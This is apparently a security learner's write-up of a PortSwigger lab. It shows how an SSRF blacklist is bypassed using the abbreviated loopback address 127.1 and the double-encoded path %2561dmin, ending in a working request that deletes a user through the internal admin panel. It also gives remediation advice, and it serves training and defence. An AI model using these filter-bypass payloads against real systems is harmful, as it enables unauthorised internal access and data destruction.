# Lab: SSRF with Blacklist-Based Input Filter

**Difficulty:** Practitioner  
**Vulnerability:** Server-Side Request Forgery (SSRF)  
**Platform:** PortSwigger Web Security Academy  
**Status:** Solved

## 1. Vulnerability Overview

This lab demonstrates how weak blacklist-based input validation can be bypassed to exploit a Server-Side Request Forgery (SSRF) vulnerability.

The application provides a stock-check functionality that accepts a user-controlled URL through the `stockApi` parameter. The backend fetches the supplied URL and returns the response to the client.

The developer implemented two weak anti-SSRF restrictions:

- A blacklist that blocks requests to localhost using its standard IP representation.
- A blacklist that blocks access to the `/admin` path.

The objective was to bypass both restrictions, access the internal administrative interface at `http://localhost/admin`, and delete the user `carlos`.

## 2. Source & Sink Identification

### Source

The user-controlled input was identified in the POST request body:

```http
POST /product/stock HTTP/1.1
Content-Type: application/x-www-form-urlencoded

stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=15&storeId=1
```

The `stockApi` parameter controls the URL requested by the backend.

### Sink

The application's backend HTTP request functionality acts as the SSRF sink.

The application fetches the supplied URL and returns the response content to the client.

**Data flow:**

```text
User-controlled stockApi parameter
            |
            v
Application-side URL validation
            |
            v
Backend HTTP request
            |
            v
Internal or external destination
            |
            v
Response returned to the client
```

## 3. Initial Request Analysis

Intercepted the stock-check request using Burp Suite and sent it to Repeater.

### Original Request

```http
POST /product/stock HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D15%26storeId%3D1
```

Decoded URL:

```text
http://stock.weliketoshop.net:8080/product/stock/check?productId=15&storeId=1
```

### Original Response

```http
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 3

601
```

The application successfully fetched the stock information and returned `601`.

This confirmed that the `stockApi` parameter was processed as a backend URL.

## 4. Vulnerable Code Analysis & Filter Investigation

The lab contained two separate blacklist restrictions. Instead of attempting to bypass both simultaneously, I tested each restriction independently.

### Test 1: Standard Localhost Access

First, replaced the original stock API URL with:

```text
http://127.0.0.1/
```

Request body:

```http
stockApi=http://127.0.0.1/
```

**Response:**

```http
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8

"External stock check blocked for security reasons"
```

**Analysis:**

The application rejected the request.

This indicated that the application was blocking the standard `127.0.0.1` localhost representation.

The first restriction was therefore identified as a localhost-related blacklist.

### Test 2: Alternative IP Representation

Instead of using the standard loopback representation, tested an alternative IPv4 representation:

```text
http://127.1/
```

**Response:**

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The response contained the application's HTML page.

**Analysis:**

The request was no longer rejected by the blacklist.

`127.1` is an alternative, abbreviated representation of the IPv4 loopback address `127.0.0.1`.

The application appeared to block the literal `127.0.0.1` string without adequately validating the destination's actual IP address.

**First restriction bypassed.**

### Test 3: Accessing the Admin Path

After bypassing the localhost restriction, attempted to access the administrative interface:

```text
http://127.1/admin
```

**Response:**

```http
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8

"External stock check blocked for security reasons"
```

**Analysis:**

The alternative localhost representation was accepted, but the request was still blocked when the `/admin` path was included.

This indicated a second restriction specifically targeting the administrative path.

The remaining challenge was to bypass the path-based blacklist.

### Test 4: Double URL Encoding

To bypass the path restriction, tested URL encoding.

Original path:

```text
/admin
```

The character `a` can be represented as `%61` after URL encoding.

For double encoding:

```text
a       -> %61
%61     -> %2561
```

Therefore:

```text
/admin
```

was changed to:

```text
/%2561dmin
```

Complete URL:

```text
http://127.1/%2561dmin
```

**Response:**

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

This time, the response contained the internal administrative interface.

**Analysis:**

The application accepted the encoded path and the backend returned the admin page.

This demonstrated a mismatch between the blacklist's interpretation of the URL and the URL parsing or decoding performed downstream.

The double-encoded representation allowed access to the administrative endpoint without triggering the path restriction.

**Second restriction bypassed.**

## 5. Proof of Concept (PoC)

After successfully accessing the administrative interface, inspected the returned HTML response.

The response contained the following user-management section:

```html
<h1>Users</h1>

<div>
    <span>wiener - </span>
    <a href="/admin/delete?username=wiener">Delete</a>
</div>

<div>
    <span>carlos - </span>
    <a href="/admin/delete?username=carlos">Delete</a>
</div>
```

This confirmed that the internal admin interface was accessible through the SSRF vulnerability.

The deletion endpoint was identified as:

```text
/admin/delete?username=carlos
```

### Final SSRF Payload

Combined both bypass techniques:

- Alternative localhost representation: `127.1`
- Double URL-encoded admin path: `%2561dmin`

Complete URL:

```text
http://127.1/%2561dmin/delete?username=carlos
```

URL-encoded POST body:

```http
stockApi=http%3A%2F%2F127.1%2F%2561dmin%2Fdelete%3Fusername%3Dcarlos
```

Sent the modified request through Burp Suite Repeater.

### Final Response

```http
HTTP/1.1 302 Found
Location: /admin
```

The application returned a redirect to the admin page after processing the request.

A `302 Found` response alone does not prove that the deletion succeeded, so additional verification was performed.

### Verification

1. Accessed the administrative interface again through the SSRF functionality.
2. Inspected the user list in the returned HTML.
3. Confirmed that the `carlos` account was no longer present.
4. Checked the PortSwigger lab status.

**Result: Lab successfully solved.**

## 6. Payload Breakdown

| Component | Purpose |
|---|---|
| `http://` | Specifies the HTTP protocol |
| `127.1` | Alternative representation of localhost |
| `%2561dmin` | Double URL-encoded representation of `admin` |
| `/delete` | Administrative user-deletion endpoint |
| `?username=carlos` | Specifies the target user |

### URL Decoding Breakdown

```text
Original:
    /%2561dmin

First decoding:
    /%61dmin

Second decoding:
    /admin
```

The important concept is that validation and downstream URL parsing can interpret the same input differently when normalization and decoding are handled inconsistently.

## 7. Attack Flow

```text
Identify stockApi parameter
          |
          v
Confirm backend URL fetching
          |
          v
Test http://127.0.0.1/
          |
          v
Blocked by localhost filter
          |
          v
Test http://127.1/
          |
          v
First restriction bypassed
          |
          v
Test http://127.1/admin
          |
          v
Blocked by admin path filter
          |
          v
Test http://127.1/%2561dmin
          |
          v
Second restriction bypassed
          |
          v
Retrieve internal admin interface
          |
          v
Identify user deletion endpoint
          |
          v
Send SSRF deletion request
          |
          v
Verify Carlos account deletion
          |
          v
Lab Solved
```

## 8. Impact

Successful exploitation of this vulnerability allowed access to an internal administrative interface that was not directly intended to be exposed to external users.

Depending on the application's internal architecture and available functionality, similar SSRF vulnerabilities may lead to:

- Unauthorized access to internal administrative interfaces.
- Access to internal services and resources.
- Unauthorized administrative actions.
- Modification or deletion of application data.
- Exposure of sensitive information accessible through internal services.

**Verified impact in this lab:** Access to the internal admin interface and successful deletion of the `carlos` user account.

Other potential impacts were not tested in this lab.

## 9. Remediation

Blacklist-based SSRF protection should be replaced with strict destination validation.

Recommended security measures:

1. **Use destination allowlisting:** Allow requests only to explicitly trusted hosts and destinations instead of relying on blacklists.

2. **Validate resolved IP addresses:** Resolve hostnames and reject loopback, private, link-local, and other restricted IP ranges, including IPv6 equivalents.

3. **Normalize URLs consistently:** Parse and normalize URLs before validation. Ensure that validation and the HTTP client interpret URLs consistently.

4. **Handle URL encoding carefully:** Prevent multiple-decoding inconsistencies and validate the final interpreted destination.

5. **Validate redirects:** Disable automatic redirects where possible, or validate every redirect destination before following it.

6. **Restrict network egress:** Use firewall rules and network segmentation to prevent application servers from accessing sensitive internal services unnecessarily.

7. **Implement proper authorization:** Internal administrative endpoints must enforce authentication and authorization independently of network location.

## 10. Key Learning Points

- Identified a backend URL-fetching functionality through the `stockApi` parameter.
- Learned how alternative IPv4 representations can bypass weak localhost string-based filtering.
- Understood how double URL encoding can expose inconsistencies between validation and downstream URL parsing.
- Practiced identifying multiple SSRF restrictions independently rather than guessing a final payload.
- Retrieved an internal administrative interface through SSRF.
- Identified and invoked an administrative endpoint through the vulnerable backend request functionality.
- Verified the actual impact instead of relying only on HTTP response status codes.

**Main takeaway:** Blacklist-based SSRF protection is unreliable when applications validate URL strings without consistently normalizing and verifying the actual destination. Effective SSRF protection requires strict destination validation, redirect handling, and network-level access controls.
